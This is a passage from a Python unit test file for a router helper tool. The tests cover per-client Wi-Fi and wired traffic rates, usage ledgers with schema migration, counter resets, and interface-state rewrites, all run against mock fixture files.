        leases.write_text("1700000000 aa:bb:cc:dd:ee:ff 192.168.1.50 phone *\n1700000000 11:22:33:44:55:66 192.168.1.60 wired *\n")
        self.env['PILOT_DHCP_LEASES'] = str(leases)

        sta_file = self.root / 'iw_station_dump.txt'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: 2000\n")

        # Client perspective: iw tx bytes (router->client) = rx_bytes/rx_total; iw rx bytes (client->router) = tx_bytes/tx_total
        # First run: initial sample (iw rx=1000, iw tx=2000 -> client rx=2000, tx=1000)
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        out1 = self.run_helper('client-rates').stdout
        data1 = json.loads(out1)
        self.assertIn('rates', data1)
        wifi1 = next(r for r in data1['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        wired1 = next(r for r in data1['rates'] if r['mac'] == '11:22:33:44:55:66')
        self.assertEqual(wifi1['rx_bytes'], 2000)
        self.assertEqual(wifi1['tx_bytes'], 1000)
        self.assertIsNone(wifi1['rx_rate'])
        self.assertIsNone(wired1['rx_bytes'])
        self.assertIsNone(wired1['rx_rate'])

        # Second run: dt = 2s, iw rx +2000 (client tx +2000 -> 1000 B/s), iw tx +4000 (client rx +4000 -> 2000 B/s)
        self.env['TEST_NOW'] = '2026-10-23T12:00:02+00:00'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 3000\n\ttx bytes: 6000\n")
        out2 = self.run_helper('client-rates').stdout
        data2 = json.loads(out2)
        wifi2 = next(r for r in data2['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(wifi2['rx_rate'], 2000.0)
        self.assertEqual(wifi2['tx_rate'], 1000.0)

        # Third run: dt = 2s, no byte increase -> rx_rate = 0.0, tx_rate = 0.0
        self.env['TEST_NOW'] = '2026-10-23T12:00:04+00:00'
        out3 = self.run_helper('client-rates').stdout
        data3 = json.loads(out3)
        wifi3 = next(r for r in data3['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(wifi3['rx_rate'], 0.0)
        self.assertEqual(wifi3['tx_rate'], 0.0)

    def test_client_rates_counter_rollover_handled_safely(self):
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        sta_file = self.root / 'iw_station_dump.txt'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 50000\n\ttx bytes: 50000\n")

        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        self.run_helper('client-rates')

        # Counter resets from 50000 to 500
        self.env['TEST_NOW'] = '2026-10-23T12:00:02+00:00'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 500\n\ttx bytes: 800\n")
        out = self.run_helper('client-rates').stdout
        data = json.loads(out)
        wifi = next(r for r in data['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(wifi['rx_rate'], 0.0)
        self.assertEqual(wifi['tx_rate'], 0.0)

    def test_client_rates_read_only_invariance(self):
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        active_before = (self.root / 'active').read_text() if (self.root / 'active').exists() else None
        force_before = (self.router / 'force').read_text() if (self.router / 'force').exists() else None

        self.run_helper('client-rates')

        active_after = (self.root / 'active').read_text() if (self.root / 'active').exists() else None
        force_after = (self.router / 'force').read_text() if (self.router / 'force').exists() else None
        self.assertEqual(active_before, active_after)
        self.assertEqual(force_before, force_after)

    def test_client_usage_wifi_and_wired_ledger(self):
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        leases = self.root / 'dhcp.leases'
        leases.write_text("1700000000 aa:bb:cc:dd:ee:ff 192.168.1.50 phone *\n1700000000 11:22:33:44:55:66 192.168.1.60 wired *\n")
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        sta_file = self.root / 'iw_station_dump.txt'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 4096\n\ttx bytes: 2048\n")
        self.env['USAGE_TABLE'] = '1'
        self.env['USAGE_NFT_UP'] = 'ether saddr 11:22:33:44:55:66 counter packets 1 bytes 10000 comment "vol"'
        self.env['USAGE_NFT_DN'] = 'ether daddr 11:22:33:44:55:66 counter packets 1 bytes 8000 comment "vol"'
        out1 = self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff', 'force').stdout
        data1 = json.loads(out1)
        self.assertEqual(data1['mac'], 'aa:bb:cc:dd:ee:ff')
        # Client perspective: iw tx bytes (2048) = download (rx_total); iw rx bytes (4096) = upload (tx_total)
        self.assertEqual(data1['rx_total'], 2048)
        self.assertEqual(data1['tx_total'], 4096)
        self.assertEqual(data1['wired'], False)
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 8192\n\ttx bytes: 6144\n")
        out2 = self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout
        data2 = json.loads(out2)
        self.assertEqual(data2['rx_total'], 6144)
        self.assertEqual(data2['tx_total'], 8192)
        wired = self.run_helper('client-usage', '11:22:33:44:55:66').stdout
        data_w = json.loads(wired)
        self.assertEqual(data_w['wired'], True)
        # Client perspective: nft down (daddr=8000) = rx_total; nft up (saddr=10000) = tx_total
        self.assertEqual(data_w['rx_total'], 8000)
        self.assertEqual(data_w['tx_total'], 10000)
        self.env['USAGE_NFT_UP'] = 'ether saddr 11:22:33:44:55:66 counter packets 2 bytes 15000 comment "vol"'
        self.env['USAGE_NFT_DN'] = 'ether daddr 11:22:33:44:55:66 counter packets 2 bytes 11000 comment "vol"'
        wired2 = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(wired2['rx_total'], 11000)
        self.assertEqual(wired2['tx_total'], 15000)
        unknown = json.loads(self.run_helper('client-usage', '00:11:22:33:44:55').stdout)
        self.assertIsNone(unknown['rx_total'])
        self.assertIsNone(unknown['tx_total'])
        self.assertIsNone(unknown['wired'])
        self.assertTrue(unknown['partial'])

        daily_file = self.router / 'client-usage' / 'daily.tsv'
        daily_rows = [f"202501{d:02d}\taa:bb:cc:dd:ee:ff\t100\t50\n" for d in range(1, 29)]
        daily_rows.extend([f"202502{d:02d}\taa:bb:cc:dd:ee:ff\t200\t75\n" for d in range(1, 10)])
        daily_file.write_text(''.join(daily_rows) + daily_file.read_text())
        long_hist = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertGreater(len(long_hist['history']), 7)
        self.assertLessEqual(len(long_hist['history']), 31)

    def _setup_bridge_port(self, port_name, port_no, rx_bytes, tx_bytes):
        brif = self.root / 'sys-net' / 'br-lan' / 'brif' / port_name
        brif.mkdir(parents=True, exist_ok=True)
        (brif / 'port_no').write_text(f'0x{port_no:x}\n')
        stats = self.root / 'sys-net' / port_name / 'statistics'
        stats.mkdir(parents=True, exist_ok=True)
        (stats / 'rx_bytes').write_text(f'{rx_bytes}\n')
        (stats / 'tx_bytes').write_text(f'{tx_bytes}\n')

    def test_wired_single_client_port_counters_in_stats_rates_and_usage(self):
        leases = self.root / 'dhcp.leases'
        leases.write_text("1700000000 11:22:33:44:55:66 198.51.100.10 wired-host *\n")
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        # Port lan2 already carries pre-existing lifetime bytes (1 GiB tx, 500 MiB rx) under flow_offloading.
        self._setup_bridge_port('lan2', 2, rx_bytes=500_000_000, tx_bytes=1_000_000_000)
        (self.root / 'brctl_showmacs.txt').write_text(
            "port no\tmac addr\t\tis local?\tageing timer\n"
            "  2\t11:22:33:44:55:66\tno\t\t   0.50\n"
        )
        # Bypassed nft counters stay tiny while port counters advance.
        self.env['USAGE_TABLE'] = '1'
        self.env['USAGE_NFT_UP'] = 'ether saddr 11:22:33:44:55:66 counter packets 1 bytes 500 comment "vol"'
        self.env['USAGE_NFT_DN'] = 'ether daddr 11:22:33:44:55:66 counter packets 1 bytes 800 comment "vol"'

        # stats emits dev_counter in client perspective with source tag: port tx_bytes = client rx, port rx_bytes = client tx
        self.assertIn('dev_counter=11:22:33:44:55:66|1000000000|500000000|E:lan2\n', self.run_helper('stats').stdout)

        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        r1 = json.loads(self.run_helper('client-rates').stdout)
        w1 = next(r for r in r1['rates'] if r['mac'] == '11:22:33:44:55:66')
        self.assertEqual(w1['rx_bytes'], 1_000_000_000)
        self.assertEqual(w1['tx_bytes'], 500_000_000)

        # First client-usage observation baselines port counters with 0 delta (does not credit pre-existing 1 GB)
        u1 = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u1['wired'], True)
        self.assertEqual(u1['partial'], False)
        self.assertEqual(u1['rx_total'], 0)
        self.assertEqual(u1['tx_total'], 0)

        # Port advances +40 MB download (port tx) / +10 MB upload (port rx) in 2 seconds
        self._setup_bridge_port('lan2', 2, rx_bytes=510_000_000, tx_bytes=1_040_000_000)
        self.env['TEST_NOW'] = '2026-10-23T12:00:02+00:00'
        r2 = json.loads(self.run_helper('client-rates').stdout)
        w2 = next(r for r in r2['rates'] if r['mac'] == '11:22:33:44:55:66')
        self.assertEqual(w2['rx_rate'], 20_000_000.0)
        self.assertEqual(w2['tx_rate'], 5_000_000.0)

        u2 = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u2['rx_total'], 40_000_000)
        self.assertEqual(u2['tx_total'], 10_000_000)
        self.assertEqual(u2['partial'], False)

    def test_wired_port_edge_cases_move_second_mac_and_reset(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        leases = self.root / 'dhcp.leases'
        leases.write_text(
            "1700000000 11:22:33:44:55:66 198.51.100.10 client-a *\n"
            "1700000000 22:33:44:55:66:77 198.51.100.11 client-b *\n"
        )
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        self.env['USAGE_TABLE'] = '1'
        self.env['USAGE_NFT_UP'] = 'ether saddr 11:22:33:44:55:66 counter packets 1 bytes 1000 comment "vol"'
        self.env['USAGE_NFT_DN'] = 'ether daddr 11:22:33:44:55:66 counter packets 1 bytes 2000 comment "vol"'
        hdr = "port no\tmac addr\t\tis local?\tageing timer\n"
        self._setup_bridge_port('lan2', 2, rx_bytes=10_000, tx_bytes=50_000)
        self._setup_bridge_port('lan3', 3, rx_bytes=9_000_000, tx_bytes=80_000_000)
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  2\t11:22:33:44:55:66\tno\t\t   0.10\n")

        self.run_helper('client-rates')
        self.run_helper('client-usage', '11:22:33:44:55:66')

        # 1) Normal increment on lan2 (+2000 rx / +500 tx)
        self._setup_bridge_port('lan2', 2, rx_bytes=10_500, tx_bytes=52_000)
        u_before_move = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u_before_move['rx_total'], 2000)
        self.assertEqual(u_before_move['tx_total'], 500)

        # 2) Device moves to lan3 (which already has 80 MB tx / 9 MB rx): must baseline with ZERO spike
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  3\t11:22:33:44:55:66\tno\t\t   0.10\n")
        self.env['TEST_NOW'] = '2026-10-23T12:00:02+00:00'
        r_moved = json.loads(self.run_helper('client-rates').stdout)
        w_moved = next(r for r in r_moved['rates'] if r['mac'] == '11:22:33:44:55:66')
        self.assertEqual(w_moved['rx_rate'], 0.0)
        self.assertEqual(w_moved['tx_rate'], 0.0)
        u_moved = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u_moved['rx_total'], 2000)
        self.assertEqual(u_moved['tx_total'], 500)

        # 3) Second MAC appears on lan3 mid-day (unmanaged switch) + client-b pushes 50 MB on lan3:
        # must fall back cleanly to nft delta for client-a without crediting client-b traffic!
        self._setup_bridge_port('lan3', 3, rx_bytes=14_000_000, tx_bytes=130_000_000)
        (self.root / 'brctl_showmacs.txt').write_text(
            hdr +
            "  3\t11:22:33:44:55:66\tno\t\t   0.20\n"
            "  3\t22:33:44:55:66:77\tno\t\t   0.05\n"
        )
        self.env['USAGE_NFT_UP'] = 'ether saddr 11:22:33:44:55:66 counter packets 2 bytes 1300 comment "vol"'
        self.env['USAGE_NFT_DN'] = 'ether daddr 11:22:33:44:55:66 counter packets 2 bytes 2700 comment "vol"'
        self.env['TEST_NOW'] = '2026-10-23T12:01:05+00:00'
        u_shared = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        # Only client-a's own post-transition nft delta (+700 rx, +300 tx), never the 50 MB switch traffic
        self.assertEqual(u_shared['rx_total'], 2700)
        self.assertEqual(u_shared['tx_total'], 800)
        stats_shared = self.run_helper('stats').stdout
        self.assertNotIn('|E:lan3', stats_shared)
        self.assertIn('dev_counter=11:22:33:44:55:66|2700|1300|N\n', stats_shared)

        # 4) Back on single-client lan3, then port resets after link bounce (counters restart from 0 -> 1500/400)
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  3\t11:22:33:44:55:66\tno\t\t   0.10\n")
        self.run_helper('client-usage', '11:22:33:44:55:66')  # re-baseline on lan3 cleanly (+0)
        self._setup_bridge_port('lan3', 3, rx_bytes=400, tx_bytes=1500)
        self.env['TEST_NOW'] = '2026-10-23T12:01:07+00:00'
        r_reset = json.loads(self.run_helper('client-rates').stdout)
        w_reset = next(r for r in r_reset['rates'] if r['mac'] == '11:22:33:44:55:66')
        self.assertEqual(w_reset['rx_rate'], 0.0)
        self.assertEqual(w_reset['tx_rate'], 0.0)
        u_reset = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u_reset['rx_total'], 2700 + 1500)
        self.assertEqual(u_reset['tx_total'], 800 + 400)

    def test_custom_wifi_ap_name_discovered_in_brif(self):
        # Remove default phy0-ap0 and provide a custom AP interface ath0 in br-lan/brif/ with wireless dir
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0')
        (self.root / 'sys-net' / 'br-lan' / 'brif' / 'ath0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'ath0' / 'wireless').mkdir(parents=True, exist_ok=True)
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:02 (on ath0)\n\trx bytes64: 1200\n\ttx bytes64: 4800\n"
        )
        self.assertIn('dev_counter=aa:bb:cc:dd:ee:02|4800|1200|W\n', self.run_helper('stats').stdout)
        rates = json.loads(self.run_helper('client-rates').stdout)
        entry = next(r for r in rates['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:02')
        self.assertEqual(entry['rx_bytes'], 4800)
        self.assertEqual(entry['tx_bytes'], 1200)
        usage = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:02').stdout)
        self.assertEqual(usage['rx_total'], 4800)
        self.assertEqual(usage['tx_total'], 1200)
        self.assertEqual(usage['wired'], False)

    def test_client_usage_v1_to_v2_migration_and_monthly_ledger(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        usage_dir = self.router / 'client-usage'
        usage_dir.mkdir(parents=True, exist_ok=True)
        leases = self.root / 'dhcp.leases'
        leases.write_text("1700000000 aa:bb:cc:dd:ee:ff 198.51.100.25 laptop *\n")
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        # Pre-existing v1 swapped history (no schema.ver): col3 had router rx (upload=50), col4 had router tx (download=500),
        # plus 12 past months to verify pruning to newest 12 months.
        legacy_rows = [f"2025{m:02d}15\taa:bb:cc:dd:ee:ff\t10\t100\n" for m in range(1, 13)]
        legacy_rows.append("20260920\taa:bb:cc:dd:ee:ff\t50\t500\n")
        legacy_rows.append("20261023\taa:bb:cc:dd:ee:ff\t1000\t9000\n")
        (usage_dir / 'daily.tsv').write_text(''.join(legacy_rows))
        # Legacy v1 snap saved in router perspective (rx=1000, tx=9000) while iw currently has rx=1200, tx=10000
        (usage_dir / 'snaps.tsv').write_text("aa:bb:cc:dd:ee:ff\t1000\t9000\t0\t0\n")
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1200\n\ttx bytes: 10000\n"
        )

        # Run 1 (migration tick): swaps v1 daily rows ONCE, sets schema.ver=2, seeds monthly.tsv, does NOT spike from snap delta
        out1 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual((usage_dir / 'schema.ver').read_text().strip(), '2')
        self.assertEqual(out1['rx_total'], 9000)
        self.assertEqual(out1['tx_total'], 1000)
        hist_sep = next(h for h in out1['history'] if h['day'] == '20260920')
        self.assertEqual(hist_sep['rx_total'], 500)
        self.assertEqual(hist_sep['tx_total'], 50)

        # Monthly ledger retains up to 12 newest distinct months with IP and swapped sums
        monthly_lines = [ln for ln in (usage_dir / 'monthly.tsv').read_text().strip().splitlines() if ln and not ln.startswith('#')]
        months_in_file = sorted({ln.split('\t')[0] for ln in monthly_lines})
        self.assertLessEqual(len(months_in_file), 12)
        self.assertIn('202610', months_in_file)
        self.assertIn('202609', months_in_file)
        m_oct_line = next(ln for ln in monthly_lines if ln.startswith('202610\taa:bb:cc:dd:ee:ff\t'))
        self.assertEqual(m_oct_line, '202610\taa:bb:cc:dd:ee:ff\t198.51.100.25\t9000\t1000')
        m_sep = next(m for m in out1['monthly'] if m['month'] == '202609')
        self.assertEqual(m_sep['rx_total'], 500)
        self.assertEqual(m_sep['tx_total'], 50)

        # Run 2 (post-migration): NO double-swap, and normal v2 delta (+3000 download, +400 upload) accumulates cleanly
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1600\n\ttx bytes: 13000\n"
        )
        out2 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(out2['rx_total'], 12000)
        self.assertEqual(out2['tx_total'], 1400)
        hist_sep2 = next(h for h in out2['history'] if h['day'] == '20260920')
        self.assertEqual(hist_sep2['rx_total'], 500)
        self.assertEqual(hist_sep2['tx_total'], 50)
        m_oct2 = next(m for m in out2['monthly'] if m['month'] == '202610')
        self.assertEqual(m_oct2['ip'], '198.51.100.25')
        self.assertEqual(m_oct2['rx_total'], 12000)
        self.assertEqual(m_oct2['tx_total'], 1400)

    def test_client_usage_interrupted_v1_migration_never_double_flips(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        usage_dir = self.router / 'client-usage'
        usage_dir.mkdir(parents=True, exist_ok=True)
        # Simulate crash after daily.tsv & monthly.tsv were already flipped and tagged #v2,
        # but before schema.ver was written (snaps.tsv still v1).
        (usage_dir / 'daily.tsv').write_text("#v2\n20261022\taa:bb:cc:dd:ee:ff\t8000\t2000\n20261023\taa:bb:cc:dd:ee:ff\t5000\t1000\n")
        (usage_dir / 'monthly.tsv').write_text("#v2\n202610\taa:bb:cc:dd:ee:ff\t198.51.100.25\t13000\t3000\n")
        (usage_dir / 'snaps.tsv').write_text("aa:bb:cc:dd:ee:ff\t1000\t5000\t0\t0\n")
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1200\n\ttx bytes: 6000\n"
        )

        # Retry after interruption: MUST NOT double-flip #v2 files, and writes schema.ver=2 immediately
        out1 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual((usage_dir / 'schema.ver').read_text().strip(), '2')
        self.assertEqual(out1['rx_total'], 5000)
        self.assertEqual(out1['tx_total'], 1000)
        hist_prev = next(h for h in out1['history'] if h['day'] == '20261022')
        self.assertEqual(hist_prev['rx_total'], 8000)
        self.assertEqual(hist_prev['tx_total'], 2000)
        m_oct = next(m for m in out1['monthly'] if m['month'] == '202610')
        self.assertEqual(m_oct['rx_total'], 13000)
        self.assertEqual(m_oct['tx_total'], 3000)

        # Second run increments cleanly from re-baselined v2 snap
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1500\n\ttx bytes: 9000\n"
        )
        out2 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(out2['rx_total'], 8000)
        self.assertEqual(out2['tx_total'], 1300)

    def test_wired_port_idle_fdb_timeout_preserves_traffic(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        hdr = "port no\tmac addr\t\tis local?\tageing timer\n"
        leases = self.root / 'dhcp.leases'
        leases.write_text(
            "1700000000 11:22:33:44:55:66 198.51.100.10 client-a *\n"
            "1700000000 22:33:44:55:66:77 198.51.100.11 client-b *\n"
        )
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        self._setup_bridge_port('lan2', 2, rx_bytes=10_000, tx_bytes=50_000)
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  2\t11:22:33:44:55:66\tno\t\t   0.10\n")

        # Initial baseline on lan2
        u1 = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u1['rx_total'], 0)
        self.assertEqual(u1['tx_total'], 0)

        # Client goes idle -> aged out of FDB for 1 tick while lan2 counters still advance
        (self.root / 'brctl_showmacs.txt').write_text(hdr)
        self._setup_bridge_port('lan2', 2, rx_bytes=11_000, tx_bytes=55_000)
        self.run_helper('client-usage', '11:22:33:44:55:66')

        # Same MAC returns to lan2 with additional bytes -> full delta since before idle MUST be kept (0 lost!)
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  2\t11:22:33:44:55:66\tno\t\t   0.05\n")
        self._setup_bridge_port('lan2', 2, rx_bytes=12_500, tx_bytes=60_000)
        u_back = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u_back['rx_total'], 10_000)
        self.assertEqual(u_back['tx_total'], 2_500)

        # Different MAC plugs into lan2 alone -> MUST reset baseline with 0 delta (never inherit client-a's port counters)
        (self.root / 'brctl_showmacs.txt').write_text(hdr + "  2\t22:33:44:55:66:77\tno\t\t   0.05\n")
        self._setup_bridge_port('lan2', 2, rx_bytes=13_000, tx_bytes=65_000)
        u_other = json.loads(self.run_helper('client-usage', '22:33:44:55:66:77').stdout)
        self.assertEqual(u_other['rx_total'], 0)
        self.assertEqual(u_other['tx_total'], 0)

    def test_stats_dev_counter_includes_source_and_bridge_fdb_fallback(self):
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0')
        # Add both an AP interface (ath0) and a STA-mode client interface (sta0)
        (self.root / 'sys-net' / 'br-lan' / 'brif' / 'ath0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'ath0' / 'wireless').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'sta0' / 'wireless').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'br-lan' / 'brif' / 'sta0').mkdir(parents=True, exist_ok=True)
        self.env['IW_MANAGED_IF'] = 'sta0'
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:02 (on ath0)\n\trx bytes: 100\n\ttx bytes: 500\n"
        )
        # Verify brctl absent falls back to `bridge fdb show br br-lan`
        (self.bin / 'brctl').unlink()
        self._setup_bridge_port('lan2', 2, rx_bytes=2000, tx_bytes=9000)
        (self.root / 'bridge_fdb.txt').write_text(
            "11:22:33:44:55:66 dev lan2 master br-lan\n"
            "00:11:22:33:44:55 dev lan2 vlan 1 master br-lan permanent\n"
        )
        stats_out = self.run_helper('stats').stdout
        # Wi-Fi counted once (sta0 skipped), wired counted via bridge fdb fallback, both carry source tag
        self.assertIn('dev_counter=aa:bb:cc:dd:ee:02|500|100|W\n', stats_out)
        self.assertIn('dev_counter=11:22:33:44:55:66|9000|2000|E:lan2\n', stats_out)

    def test_client_usage_offload_marks_nft_fallback_and_nss_wifi_partial(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        (self.root / 'iw_station_dump.txt').write_text('')
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0].flow_offloading': '1',
        }))
        hdr = "port no\tmac addr\t\tis local?\tageing timer\n"
        leases = self.root / 'dhcp.leases'
        leases.write_text(
            "1700000000 11:22:33:44:55:66 198.51.100.10 switch-dev *\n"
            "1700000000 22:33:44:55:66:77 198.51.100.11 switch-peer *\n"
            "1700000000 33:44:55:66:77:88 198.51.100.12 direct-wired *\n"
        )
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        self.env['USAGE_TABLE'] = '1'
        self.env['USAGE_NFT_UP'] = 'ether saddr 11:22:33:44:55:66 counter packets 2 bytes 5000 comment "vol"'
        self.env['USAGE_NFT_DN'] = 'ether daddr 11:22:33:44:55:66 counter packets 2 bytes 8000 comment "vol"'
        self._setup_bridge_port('lan2', 2, rx_bytes=100, tx_bytes=200)
        self._setup_bridge_port('lan3', 3, rx_bytes=300, tx_bytes=600)
        (self.root / 'brctl_showmacs.txt').write_text(
            hdr +
            "  2\t11:22:33:44:55:66\tno\t\t   0.10\n"
            "  2\t22:33:44:55:66:77\tno\t\t   0.10\n"
            "  3\t33:44:55:66:77:88\tno\t\t   0.10\n"
        )
        # Switch fallback under flow_offloading=1 MUST report partial=True even with non-zero bytes
        u_switch = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66').stdout)
        self.assertEqual(u_switch['wired'], True)
        self.assertEqual(u_switch['partial'], True)
        self.assertGreater(u_switch['updated_at'], 0)

        # Single-client LAN port lan3 MUST report partial=False even under flow_offloading=1
        u_direct = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_direct['wired'], True)
        self.assertEqual(u_direct['partial'], False)

        # Wi-Fi without NSS offload -> partial=False; with ath11k nss_offload=Y -> partial=True
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 200\n\ttx bytes: 1000\n"
        )
        u_wifi = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(u_wifi['partial'], False)

        nss_file = self.root / 'nss_offload'
        nss_file.write_text('Y\n')
        self.env['PILOT_NSS_OFFLOAD'] = str(nss_file)
        self.env['TEST_NOW'] = '2026-10-23T12:00:05+00:00'
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 400\n\ttx bytes: 2500\n"
        )
        u_wifi_nss = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(u_wifi_nss['partial'], True)
        self.assertEqual(u_wifi_nss['rx_total'], 2500)
        self.assertGreater(u_wifi_nss['updated_at'], u_wifi['updated_at'])

    def _state_line(self, name, ts, proto, **fields):
        base = {
            'enabled': '1', 'ipaddr': '', 'netmask': '', 'gateway': '', 'broadcast': '',
            'dns': '', 'zone': '', 'mtu': '', 'metric': '', 'macaddr': '', 'mssfix': '',
            'reqprefix': '', 'ip6addr': '', 'ip6gw': '', 'ip6prefix': '', 'username': '',
        }
        base.update(fields)
        parts = [
            f'name={name}', f'ts={ts}', f'proto={proto}', f'enabled={base["enabled"]}',
            f'ipaddr={base["ipaddr"]}', f'netmask={base["netmask"]}', f'gateway={base["gateway"]}',
            f'broadcast={base["broadcast"]}', f'dns={base["dns"]}', f'zone={base["zone"]}',
            f'mtu={base["mtu"]}', f'metric={base["metric"]}', f'macaddr={base["macaddr"]}',
            f'mssfix={base["mssfix"]}', f'reqprefix={base["reqprefix"]}', f'ip6addr={base["ip6addr"]}',
            f'ip6gw={base["ip6gw"]}', f'ip6prefix={base["ip6prefix"]}', f'username={base["username"]}',
        ]
        return '\t'.join(parts)

    def test_iface_state_rewrites_one_port_and_keeps_the_others(self):
        state = self.root / 'pilot-ifaces'
        wan = self._state_line('wan', 111, 'dhcp', zone='wan')
        wan6 = self._state_line('wan6', 333, 'dhcpv6', zone='wan')
        lan = self._state_line('lan', 222, 'static', ipaddr='192.168.1.1', netmask='255.255.255.0', zone='lan')
        state.write_text(wan + '\n' + wan6 + '\n' + lan + '\n')

        res = self.run_helper('iface-state', '192.168.1.1', 'wan', stdin='proto=static\nenabled=1\nzone=wan\n')
        self.assertIn('ok', res.stdout)
        text = state.read_text()
        rows = [line for line in text.splitlines() if line]
        self.assertEqual(len(rows), 3)
        self.assertIn(wan6, rows, 'wan6 keeps its own timestamp and row')
        self.assertIn(lan, rows, 'lan keeps its own timestamp and row')
        rewritten = next(line for line in rows if line.startswith('name=wan\t'))
        self.assertIn('proto=static', rewritten)
        self.assertNotIn('\tts=111\t', rewritten)
        self.assertFalse((self.root / 'pilot-ifaces-wan').exists())
        self.assertFalse(any(p.name.startswith('pilot-ifaces-') for p in self.root.iterdir()))

        # A second port's rewrite still does not touch the row just written.
        wan_after = rewritten
        self.run_helper('iface-state', '192.168.1.1', 'lan', stdin='proto=dhcp\nzone=lan\n')
        text = state.read_text()
        self.assertIn(wan_after, text.splitlines())
        self.assertIn(wan6, text.splitlines())
        lan_row = next(line for line in text.splitlines() if line.startswith('name=lan\t'))
        self.assertIn('proto=dhcp', lan_row)
        self.assertNotIn('\tts=222\t', lan_row)

    def test_iface_state_requires_router_and_one_port(self):
        state = self.root / 'pilot-ifaces'
        lan = self._state_line('lan', 222, 'static', zone='lan')
        state.write_text(lan + '\n')
        self.run_helper('iface-state', '192.168.1.1', ok=False)
        self.assertEqual(state.read_text(), lan + '\n')
        self.run_helper('iface-state', '192.168.1.1', 'wan', 'lan', ok=False)
        self.assertEqual(state.read_text(), lan + '\n')
